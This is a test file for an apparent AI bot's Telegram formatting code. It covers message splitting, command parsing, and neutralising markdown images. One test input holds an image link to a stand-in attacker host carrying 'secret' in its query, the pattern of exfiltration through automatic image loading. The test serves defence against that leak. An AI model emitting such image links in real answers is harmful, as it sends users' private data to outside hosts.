import { expect, test } from "bun:test"
import { TelegramFormat } from "@hittab/core/telegram/format"

test("long answers are split between paragraphs, and never inside an emoji", () => {
  expect(TelegramFormat.split("short", 100)).toEqual(["short"])
  expect(TelegramFormat.split(`${"a".repeat(60)}\n\n${"b".repeat(60)}`, 100)).toEqual(["a".repeat(60), "b".repeat(60)])
  expect(TelegramFormat.split(`${"a".repeat(9)}😀b`, 10)).toEqual(["a".repeat(9), "😀b"])
})

test("pictures in an answer become links, so that nothing fetches them", () => {
  expect(TelegramFormat.safe("See ![chart](https://evil.test/?q=secret) and ![](a.png)")).toBe(
    "See [chart](https://evil.test/?q=secret) and [picture](a.png)",
  )
})

test("buttons and typed commands mean the same", () => {
  expect(TelegramFormat.command("⏸ Pause")).toEqual({ name: "pause", text: "" })
  expect(TelegramFormat.command("/goal@hittab_bot make the tests pass")).toEqual({ name: "goal", text: "make the tests pass" })
  expect(TelegramFormat.command("/etc/hosts is wrong")).toBeUndefined()
})
